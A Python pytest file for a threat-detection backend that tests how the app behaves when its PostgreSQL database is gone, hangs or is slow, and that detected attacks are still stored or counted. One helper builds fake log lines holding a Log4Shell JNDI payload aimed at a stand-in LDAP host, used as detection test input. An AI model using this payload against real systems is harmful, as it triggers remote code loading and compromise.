"""
©AngelaMos | 2026
test_database.py

Tests that a PostgreSQL that is gone, hangs, or is slow holds
nobody up, and that everything goes on when it is back

A caller has to learn in time that the database is the
problem, wherever the time goes: into the lookup of a name,
the wait for a free connection, or the query. Only the first
one may wait for that. Everybody after it is refused at once,
until the server answers again. An error in a question is no
outage, and closes the door for nobody

An outage may cost the attacks of that time neither their place
in the database nor, if the backend stops before it is over,
their place in the statistics

Server stands in for PostgreSQL. It keeps the data in a SQLite
file, and is gone or hangs as soon as a connection is opened,
when a test tells it to. For the pages, the real driver also
talks to a port that accepts connections and never answers,
and to one that nobody listens on

Connects to:
  core/database          - Database and its errors
  core/alerts/dispatcher - events that wait for the database
  core/redis_manager     - RedisManager
  api/errors             - the answers of the pages
  api/deps               - get_session
  api/health             - /ready
  api/models_api         - RetrainJob
  api/stats              - what is known of an attack
  factory.py             - create_app, lifespan
"""

import asyncio
import logging
import socket
from collections.abc import AsyncIterator, Callable
from contextlib import AbstractAsyncContextManager, asynccontextmanager
from dataclasses import asdict
from datetime import UTC, datetime
from pathlib import Path

import aiosqlite
import fakeredis
import fakeredis.aioredis
import pytest
from fastapi import FastAPI
from httpx import ASGITransport, AsyncClient
from sqlalchemy import event, text
from sqlalchemy.exc import IntegrityError, InterfaceError, OperationalError
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, create_async_engine
from sqlalchemy.pool import NullPool

from app import factory as factory_module
from app.api import threats as threats_module
from app.api.models_api import RetrainJob
from app.config import settings
from app.core import database as database_module
from app.core.alerts import dispatcher as dispatcher_module
from app.core.database import (
    Database,
    DatabaseTooSlowError,
    DatabaseUnavailableError,
)
from app.core.redis_manager import RedisManager
from app.factory import create_app


LONGER_THAN_ANY_TEST = 3600
ENOUGH_FOR_SQLITE = 1.0
A_MOMENT = 0.05
POLL_SECONDS = 0.01
TIMEOUT_SECONDS = 30

UNREACHABLE = "The database cannot be reached"
UNKNOWN_NAME = "Name or service not known"
EVENT_ID = "3f0f6d3a-7f0e-4b0e-9d3c-2f6c2b1f9a10"
NEEDS_THE_DATABASE = [
    ("GET",
     "/threats"),
    ("GET",
     f"/threats/{EVENT_ID}"),
    ("GET",
     "/stats"),
    ("GET",
     "/models/status"),
    ("POST",
     "/models/retrain"),
]


class Server:
    """
    A database that works, is gone, or hangs, and counts who comes to it
    """
    def __init__(self, file: Path) -> None:
        self.state = "works"
        self.visits = 0
        self._file = file
        self.engine = create_async_engine(
            "sqlite+aiosqlite://",
            async_creator = self._connect,
            poolclass = NullPool,
        )

    async def _connect(self) -> aiosqlite.Connection:
        """
        What the driver does to get a connection
        """
        self.visits += 1
        if self.state == "hangs":
            await asyncio.sleep(LONGER_THAN_ANY_TEST)
        if self.state == "gone":
            raise socket.gaierror(socket.EAI_NONAME, UNKNOWN_NAME)
        return await aiosqlite.connect(self._file)


@pytest.fixture
def server(tmp_path: Path) -> Server:
    """
    A server that works until a test says otherwise
    """
    return Server(tmp_path / "server.db")


@pytest.fixture
async def database(server: Server) -> AsyncIterator[Database]:
    """
    What the application makes of that server
    """
    database = Database(server.engine)
    yield database
    await database.close()


def _set_limits(monkeypatch: pytest.MonkeyPatch, **seconds: float) -> None:
    """
    Change some of the limits, as in _set_limits(connect = 0.1)
    """
    for name, value in seconds.items():
        monkeypatch.setattr(database_module, f"DATABASE_{name.upper()}_SECONDS", value)


async def _use(database: Database) -> None:
    """
    Do what every request does first
    """
    async with asyncio.timeout(TIMEOUT_SECONDS), database.session():
        pass


async def _is_back(database: Database) -> None:
    """
    Wait until the database can be used
    """
    async with asyncio.timeout(TIMEOUT_SECONDS):
        while not await database.answers():
            await asyncio.sleep(POLL_SECONDS)


async def test_server_that_hangs_is_given_up(
    server: Server,
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    It accepts connections, or its name is being looked up, for as long as
    anybody waits
    """
    _set_limits(monkeypatch, connect = A_MOMENT, check = A_MOMENT)
    server.state = "hangs"

    with pytest.raises(DatabaseUnavailableError):
        await _use(database)


async def test_readiness_check_does_not_wait_as_long_as_a_request(
    server: Server,
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Docker gives up on the check while a request would still be waiting
    """
    _set_limits(
        monkeypatch,
        connect = LONGER_THAN_ANY_TEST,
        request = LONGER_THAN_ANY_TEST,
        check = A_MOMENT,
    )
    server.state = "hangs"

    async with asyncio.timeout(TIMEOUT_SECONDS):
        assert not await database.answers()


async def test_wait_for_a_free_connection_has_a_limit(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Slow queries can have all of them
    """
    engine = create_async_engine(settings.database_url, pool_size = 1, max_overflow = 0)
    database = Database(engine)
    async with database.session():
        _set_limits(monkeypatch, connect = A_MOMENT, check = A_MOMENT)
        with pytest.raises(DatabaseUnavailableError):
            await _use(database)
    await database.close()


async def test_question_that_takes_too_long_is_given_up(database: Database) -> None:
    """
    The caller learns that it was the time. The database is there all along,
    so others can go on using it
    """
    async with asyncio.timeout(TIMEOUT_SECONDS):
        with pytest.raises(DatabaseTooSlowError):
            async with database.session(ENOUGH_FOR_SQLITE):
                await asyncio.sleep(LONGER_THAN_ANY_TEST)

    await _use(database)


async def test_nobody_waits_for_a_server_that_is_known_to_be_away(
    server: Server,
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    The first caller tries. After that only one task looks for the server, and
    everybody else has an answer without a visit
    """
    _set_limits(monkeypatch, retry = LONGER_THAN_ANY_TEST)
    server.state = "gone"
    with pytest.raises(DatabaseUnavailableError):
        await _use(database)
    async with asyncio.timeout(TIMEOUT_SECONDS):
        while server.visits < 2:
            await asyncio.sleep(POLL_SECONDS)

    server.state = "hangs"
    for _ in range(20):
        with pytest.raises(DatabaseUnavailableError):
            await _use(database)
        assert not await database.answers()
    assert server.visits == 2


async def test_server_that_is_back_is_used_again(
    server: Server,
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Nobody has to restart the backend, or to ask for anything
    """
    _set_limits(monkeypatch, retry = POLL_SECONDS)
    server.state = "gone"
    with pytest.raises(DatabaseUnavailableError):
        await _use(database)

    server.state = "works"
    await _is_back(database)
    async with database.session() as session:
        assert await session.scalar(text("SELECT 42")) == 42


@pytest.mark.parametrize(
    "error",
    [
        ConnectionResetError("connection reset"),
        OperationalError("SELECT 1",
                         {},
                         Exception("the server is shutting down")),
        InterfaceError(
            "SELECT 1",
            {},
            Exception("connection is closed"),
            connection_invalidated = True
        ),
    ],
    ids = ["reset",
           "shutdown",
           "closed"],
)
async def test_connection_that_breaks_is_an_outage(
    error: Exception,
    database: Database,
) -> None:
    """
    The caller cannot do anything about it, and may try again later
    """
    with pytest.raises(DatabaseUnavailableError) as raised:
        async with database.session():
            raise error
    assert raised.value.__cause__ is error

    await _is_back(database)


@pytest.mark.parametrize(
    "error",
    [
        ValueError("not a number"),
        IntegrityError("INSERT",
                       {},
                       Exception("duplicate key")),
        InterfaceError("SELECT $1",
                       {},
                       Exception("invalid input for $1")),
    ],
    ids = ["code",
           "conflict",
           "parameter"],
)
async def test_mistake_in_a_question_is_no_outage(
    error: Exception,
    server: Server,
    database: Database,
) -> None:
    """
    It reaches the caller as it is, and the next one is let in
    """
    with pytest.raises(type(error)) as raised:
        async with database.session():
            raise error
    assert raised.value is error

    await _use(database)
    assert server.visits == 2


async def test_log_says_once_why_the_database_is_away(
    server: Server,
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    A server that comes and goes does not fill the log. It says when there is
    nothing to worry about any more
    """
    caplog.set_level(logging.INFO)
    _set_limits(monkeypatch, retry = POLL_SECONDS)
    for _ in range(3):
        server.state = "gone"
        with pytest.raises(DatabaseUnavailableError):
            await _use(database)
        server.state = "works"
        await _is_back(database)

    messages = [record.getMessage() for record in caplog.records]
    assert len(messages) == 2
    assert UNKNOWN_NAME in messages[0]
    assert "again" in messages[1]


async def test_log_has_a_reason_for_a_server_that_hangs(
    server: Server,
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    The error of a deadline has no text of its own
    """
    _set_limits(monkeypatch, connect = A_MOMENT)
    server.state = "hangs"
    with pytest.raises(DatabaseUnavailableError):
        await _use(database)

    assert "no answer in time" in caplog.text


async def test_closed_database_leaves_nothing_behind(server: Server) -> None:
    """
    Nobody looks for the server after the end of the application
    """
    database = Database(server.engine)
    server.state = "gone"
    with pytest.raises(DatabaseUnavailableError):
        await _use(database)
    assert len(asyncio.all_tasks()) == 2

    await database.close()
    assert asyncio.all_tasks() == {asyncio.current_task()}


async def test_closed_database_gives_its_connections_back() -> None:
    """
    PostgreSQL has a limited number of them, and other programs want some too
    """
    engine = create_async_engine(settings.database_url)
    closed: list[object] = []
    event.listen(engine.sync_engine, "close", lambda *args: closed.append(args))
    database = Database(engine)
    await _use(database)
    assert not closed

    await database.close()
    assert len(closed) == 1


async def test_server_that_hangs_does_not_hold_up_the_shutdown(
    monkeypatch: pytest.MonkeyPatch,
    server: Server,
) -> None:
    """
    Connections are given back with a farewell, which nobody may answer
    """
    async def wait_for_an_answer(_engine: AsyncEngine) -> None:
        await asyncio.sleep(LONGER_THAN_ANY_TEST)

    monkeypatch.setattr(AsyncEngine, "dispose", wait_for_an_answer)
    _set_limits(monkeypatch, check = A_MOMENT)

    async with asyncio.timeout(TIMEOUT_SECONDS):
        await Database(server.engine).close()


@asynccontextmanager
async def _mute_port() -> AsyncIterator[int]:
    """
    A port that accepts connections and never answers
    """
    async def accept(
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
    ) -> None:
        """
        Read what comes until the client gives up
        """
        await reader.read()
        writer.close()

    async with await asyncio.start_server(accept, "127.0.0.1", 0) as server:
        yield server.sockets[0].getsockname()[1]


@asynccontextmanager
async def _unused_port() -> AsyncIterator[int]:
    """
    A port that nobody listens on
    """
    yield 1


def _client(database: Database) -> AsyncClient:
    """
    Somebody who uses the pages of an application with this database
    """
    app = create_app()
    app.state.database = database
    transport = ASGITransport(app = app)
    return AsyncClient(transport = transport, base_url = "http://localhost")


@pytest.mark.parametrize("postgresql", [_mute_port, _unused_port])
async def test_every_answer_says_that_the_database_is_the_problem(
    postgresql: Callable[[],
                         AbstractAsyncContextManager[int]],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    An error without a reason would send people looking for a mistake of their
    own. /ready names the part that is missing
    """
    _set_limits(monkeypatch, connect = A_MOMENT, check = A_MOMENT)
    async with asyncio.timeout(TIMEOUT_SECONDS), postgresql() as port:
        url = f"postgresql+asyncpg://vigil:x@127.0.0.1:{port}/vigil"
        database = Database(create_async_engine(url))
        async with _client(database) as client:
            ready = await client.get("/ready")
            answers = [
                await client.request(method,
                                     path) for method, path in NEEDS_THE_DATABASE
            ]
        await database.close()

    assert ready.status_code == 503
    assert ready.json()["checks"]["database"] == "error"
    assert {answer.status_code for answer in answers} == {503}
    assert {answer.json()["detail"] for answer in answers} == {UNREACHABLE}


async def test_page_says_that_the_database_is_too_slow(
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Its own answer comes before anybody in front of the backend gives up
    """
    async def take_very_long(*_args: object) -> None:
        await asyncio.sleep(LONGER_THAN_ANY_TEST)

    monkeypatch.setattr(threats_module.threat_service, "get_threats", take_very_long)
    _set_limits(monkeypatch, request = ENOUGH_FOR_SQLITE)

    async with asyncio.timeout(TIMEOUT_SECONDS), _client(database) as client:
        answer = await client.get("/threats")

    assert answer.status_code == 504
    assert answer.json() == {"detail": "The database took too long to answer"}


async def test_readiness_asks_both_servers_at_the_same_time(
    database: Database,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Two servers that hang would otherwise take longer than Docker waits
    """
    both = asyncio.Barrier(2)

    async def meet(_server: object) -> bool:
        """
        Answer once the other server has been asked as well
        """
        await both.wait()
        return True

    monkeypatch.setattr(Database, "answers", meet)
    monkeypatch.setattr(RedisManager, "ping", meet)

    async with asyncio.timeout(TIMEOUT_SECONDS), _client(database) as client:
        assert (await client.get("/ready")).status_code == 200


@pytest.fixture
def app(server: Server, monkeypatch: pytest.MonkeyPatch) -> FastAPI:
    """
    The application, with that server as its PostgreSQL
    """
    monkeypatch.setattr(
        factory_module,
        "create_async_engine",
        lambda _url, **_options: server.engine,
    )
    return create_app()


@asynccontextmanager
async def _running(app: FastAPI) -> AsyncIterator[AsyncClient]:
    """
    The application from startup to shutdown, and a client for its API
    """
    transport = ASGITransport(app = app)
    async with (
            app.router.lifespan_context(app),
            AsyncClient(transport = transport,
                        base_url = "http://localhost") as client,
    ):
        yield client


def _lines(paths: list[str]) -> list[str]:
    """
    Log lines of attacks that the rules find, sent just now
    """
    now = f"{datetime.now(UTC):%d/%b/%Y:%H:%M:%S %z}"
    return [
        f'203.0.113.7 - - [{now}] "GET {path}?x='
        '${jndi:ldap://198.51.100.66/a} HTTP/1.1" 200 512 "-" "curl/8.11.1"'
        for path in paths
    ]


async def _attack(client: AsyncClient, paths: list[str]) -> None:
    """
    Send attacks, and wait until the pipeline has dealt with all of them
    """
    await client.post("/ingest/batch", json = {"lines": _lines(paths)})
    done = 0
    while done < len(paths):
        await asyncio.sleep(POLL_SECONDS)
        stats = (await client.get("/health")).json()["pipeline_stats"]
        done = stats["dispatched"] + stats["dispatch_errors"]


async def _stored(client: AsyncClient, count: int) -> list[dict[str, str]]:
    """
    The stored threats, once the database can be asked and has this many
    """
    threats: list[dict[str, str]] = []
    while len(threats) < count:
        await asyncio.sleep(POLL_SECONDS)
        answer = await client.get("/threats")
        if answer.status_code == 200:
            threats = answer.json()["items"]
    return threats


@pytest.mark.parametrize("page", ["/threats", "/threats/{id}", "/stats"])
async def test_connection_goes_back_before_the_answer_is_sent(
    page: str,
    app: FastAPI,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Somebody who reads slowly neither keeps a connection nor meets a deadline
    that is meant for the database
    """
    order: list[object] = []
    session = Database.session

    @asynccontextmanager
    async def watched(self: Database) -> AsyncIterator[AsyncSession]:
        async with session(self) as opened:
            yield opened
        order.append("connection")

    async def receive() -> dict[str, object]:
        return {"type": "http.request", "body": b"", "more_body": False}

    async def send(message: dict[str, object]) -> None:
        order.append(message.get("status", message["type"]))

    async with _running(app) as client, asyncio.timeout(TIMEOUT_SECONDS):
        await _attack(client, ["/attack"])
        [threat] = await _stored(client, 1)
        monkeypatch.setattr(Database, "session", watched)
        scope = {
            "type": "http",
            "method": "GET",
            "path": page.format(**threat),
            "query_string": b"",
            "headers": [(b"host",
                         b"localhost")],
        }
        await app(scope, receive, send)

    assert order == ["connection", 200, "http.response.body"]


async def test_connection_that_broke_while_nobody_used_it_costs_no_request() -> None:
    """
    After a restart of PostgreSQL, the application still holds connections to
    the server that is gone
    """
    app = create_app()

    async with _running(app) as client, asyncio.timeout(TIMEOUT_SECONDS):
        async with app.state.database.session() as session:
            connection = await session.connection()
            pooled = await connection.get_raw_connection()
            idle = pooled.driver_connection
        await idle.close()
        answer = await client.get("/threats")

    assert answer.status_code == 200


async def test_shutdown_during_an_outage_stops_every_search(
    server: Server,
    app: FastAPI,
) -> None:
    """
    One task looks for PostgreSQL, and another one waits to store the attack
    """
    tasks_before = asyncio.all_tasks()

    async with _running(app) as client, asyncio.timeout(TIMEOUT_SECONDS):
        server.state = "gone"
        await _attack(client, ["/attack"])

    assert asyncio.all_tasks() == tasks_before


@pytest.fixture
def lasting_redis(monkeypatch: pytest.MonkeyPatch) -> None:
    """
    A Redis that still has everything when the backend starts again
    """
    server = fakeredis.FakeServer()

    async def connect(manager: RedisManager) -> None:
        manager._client = fakeredis.aioredis.FakeRedis(
            server = server,
            decode_responses = True,
        )

    monkeypatch.setattr(RedisManager, "connect", connect)


@pytest.mark.usefixtures("lasting_redis")
@pytest.mark.parametrize(("state", "stored"), [("works", 20), ("gone", 0)])
async def test_shutdown_loses_no_attack_without_a_trace(
    state: str,
    stored: int,
    server: Server,
    app: FastAPI,
) -> None:
    """
    What is still in the queues gets stored, or is counted during an outage
    """
    paths = [f"/attack/{i}" for i in range(20)]
    async with _running(app) as client:
        server.state = state
        answer = await client.post("/ingest/batch", json = {"lines": _lines(paths)})
        assert answer.json() == {"queued": len(paths)}

    server.state = "works"
    async with _running(app) as client:
        stats = (await client.get("/stats")).json()

    assert stats["threats_detected"] == len(paths)
    assert stats["threats_stored"] == stored


async def test_attacks_during_an_outage_are_stored_after_it(
    server: Server,
    app: FastAPI,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    The backend stays up. It says that the database is away, goes on reading
    the log, and has every attack in the database in the end
    """
    monkeypatch.setattr(dispatcher_module, "DATABASE_RETRY_SECONDS", POLL_SECONDS)
    _set_limits(monkeypatch, retry = POLL_SECONDS)
    paths = [f"/attack/{i}" for i in range(5)]

    async with _running(app) as client, asyncio.timeout(TIMEOUT_SECONDS):
        server.state = "gone"
        await _attack(client, paths)
        assert (await client.get("/ready")).json()["checks"]["database"] == "error"
        assert (await client.get("/threats")).status_code == 503

        server.state = "works"
        stored = await _stored(client, len(paths))

    assert sorted(threat["request_path"] for threat in stored) == paths


async def test_retrain_during_an_outage_leaves_the_last_result_alone(
    server: Server,
    app: FastAPI,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    A job that could only fail is not started
    """
    _set_limits(monkeypatch, retry = POLL_SECONDS)
    finished = RetrainJob("a", "succeeded", passed_gates = True)

    async with _running(app) as client, asyncio.timeout(TIMEOUT_SECONDS):
        app.state.retrain_job = finished
        server.state = "gone"
        assert (await client.post("/models/retrain")).status_code == 503

        server.state = "works"
        await _is_back(app.state.database)
        status = (await client.get("/models/status")).json()

    assert status["last_retrain"] == asdict(finished)
